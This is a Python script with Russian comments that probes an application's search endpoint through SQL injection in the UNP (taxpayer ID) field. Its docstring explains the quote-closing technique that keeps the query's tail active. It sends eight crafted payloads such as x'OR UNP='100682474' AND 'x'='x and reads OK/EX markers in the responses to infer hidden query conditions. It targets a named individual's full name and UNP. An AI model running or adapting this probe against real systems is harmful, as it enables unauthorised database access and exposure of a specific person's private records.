"""Проба условий поиска приложения (F-14, канал A).

Вопрос: какие условия стоят в SQL приложения *после* поля УНП. Ответ
находится так: подстановка закрывается не «--», а кавычкой — тогда
хвост запроса остаётся живым и накладывается на подставленное условие:

    значение поля:  x'OR UNP='100682474' AND 'x'='x
    SQL:            WHERE UNP='x' OR UNP='100682474' AND 'x'='x' AND <хвост>

Ответ //OK означает, что строка удовлетворяет и хвосту. Так можно
отделить «не совпало ФИО» от «не совпал УНП» и от «совпало, но результат
не показывается».

    python3 probe_appmatch.py
"""
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cporacle import post_raw  # noqa: E402

SUBJECT_UNP = '100682474'
SUBJECT_FIO = 'Лесковская Тамара Афанасьевна'
SUBJECT_FIO_CP = 'Лесковская Тамара Афанасьевна'

CASES = [
    # (подпись, ФИО в поле, значение поля УНП)
    ('исходная пара', SUBJECT_FIO, SUBJECT_UNP),
    ('УНП, другое ФИО', 'ХХХ ХХХ ХХХ', SUBJECT_UNP),
    ('УНП, пустое ФИО', '', SUBJECT_UNP),
    ('ФИО, пустой УНП', SUBJECT_FIO, ''),
    ('хвост с УНП', SUBJECT_FIO, "x'OR UNP='100682474' AND 'x'='x"),
    ('хвост без УНП', SUBJECT_FIO, "x'OR 1=1 AND 'x'='x"),
    ('хвост, ФИО другое', 'ХХХ ХХХ ХХХ', "x'OR UNP='100682474' AND 'x'='x"),
    ('хвост, УНП другой', SUBJECT_FIO, "x'OR UNP='999999999' AND 'x'='x"),
]


def run(label, fio, unp):
    raw = unp.encode('cp1251', 'replace') if unp else b''
    started = time.time()
    try:
        status, data = post_raw(raw, fio=fio.encode('utf-8'))
    except Exception as exc:  # noqa: BLE001
        print('%-22s ошибка: %s' % (label, exc))
        return None
    text = data.decode('utf-8', 'replace')
    marker = 'OK' if '//OK[' in text else ('EX' if '//EX[' in text else '?')
    print('%-22s HTTP %s  %s  %4d Б  %.2f с' % (label, status, marker,
                                                 len(data), time.time() - started))
    return marker


if __name__ == '__main__':
    for case in CASES:
        run(*case)
